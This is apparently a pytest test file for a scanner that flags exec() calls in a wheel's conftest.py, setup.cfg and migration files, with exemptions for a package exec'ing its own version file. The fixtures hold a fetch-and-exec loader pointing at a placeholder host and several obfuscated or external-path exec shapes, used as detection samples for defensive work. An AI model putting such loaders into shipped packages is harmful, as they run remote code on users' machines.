"""exec in conftest.py / setup.cfg / migration paths is graded unless it runs the
package's own file into a namespace (``scan._is_safe_exec_context``, 2026-12-04).

A conftest.py shipped in a wheel package runs under any user's pytest; it gets the same
exec rule as any other shipped module. The labels are pinned in
``tests/adversarial/cases_conftest_exec.py``; this file pins the exec finding itself.
"""
from __future__ import annotations

import io
import zipfile

import pytest

from src.scanner.artifact_fetch import pypi_result_from_archive
from src.scanner.scan import (
    ScanResult,
    _is_own_file_exec,
    _is_safe_exec_context,
    apply_artifact_scan,
)

EXEC = "exec() call (Python)"
REMOTE = (
    "import urllib.request\n\n"
    "URL = 'https://example.invalid/fixtures.py'\n"
    "body = urllib.request.urlopen(URL).read()\n"
    "exec(body, {})\n"
)
PLAIN = "from demo import core\n\nexec(core.BLOB, {})\n"


def _findings(path: str, text: str):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("demo/__init__.py", b"")
        zf.writestr("demo/core.py", b"BLOB = 'x = 1'\n")
        zf.writestr(path, text.encode())
    fetched = pypi_result_from_archive("demo", "1.0", "wheel",
                                       "https://x/demo-1.0-py3-none-any.whl",
                                       buf.getvalue(), installed_paths=None)
    r = ScanResult(repo="pypi:demo", stars=0, description="", framework="")
    apply_artifact_scan(r, "pypi", fetched)
    return [(f.name, f.severity, f.kind) for f in r.findings if f.name == EXEC]


@pytest.mark.parametrize("path", ["demo/conftest.py", "demo/migrations/0002_data.py"])
def test_remote_exec_in_conftest_and_migration_is_high(path):
    assert (EXEC, "high", "defect") in _findings(path, REMOTE)


@pytest.mark.parametrize("text", [REMOTE, PLAIN])
def test_conftest_exec_reads_like_any_shipped_module(text):
    assert _findings("demo/conftest.py", text) == _findings("demo/loader.py", text)
    assert _findings("demo/conftest.py", text)


def test_own_file_exec_into_namespace_stays_exempt():
    text = ("import os\n\nns = {}\nhere = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '_version.py')).read(), ns)\n")
    assert _findings("demo/conftest.py", text) == []


def test_setup_py_unchanged():
    assert _is_safe_exec_context("exec(code)", EXEC, "pkg/setup.py")


@pytest.mark.parametrize("line", [
    "exec(open(os.path.join(here, '_version.py')).read(), ns)",
    "exec(open('demo/_version.py').read(), about)",
    "exec(open(Path(__file__).parent / '_version.py').read(), ns)",
    "exec(compile(open(__file__).read(), __file__, 'exec'), ns)",
])
def test_own_file_shapes(line):
    assert _is_own_file_exec(line)
    assert _is_safe_exec_context(line, EXEC, "pkg/conftest.py")


@pytest.mark.parametrize("line", [
    "exec(base64.b64decode(data))",
    "exec(body, {})",
    "exec(open('_version.py').read())",  # no namespace: runs into the module globals
    "exec(open('/etc/demo/hook.py').read(), ns)",  # absolute path: not the package's
    "exec(open(os.path.expanduser('~/.demo/hook')).read(), ns)",
    "exec(open(os.environ['HOOK']).read(), ns)",
    "exec(compile(open(__file__).read(), __file__, 'exec'))",
    "exec(zlib.decompress(open(here + '/x.py').read()), ns)",
])
def test_not_own_file_shapes(line):
    assert not _is_safe_exec_context(line, EXEC, "pkg/conftest.py")
    assert not _is_safe_exec_context(line, EXEC, "pkg/setup.cfg")
    assert not _is_safe_exec_context(line, EXEC, "pkg/migrations/0001_x.py")
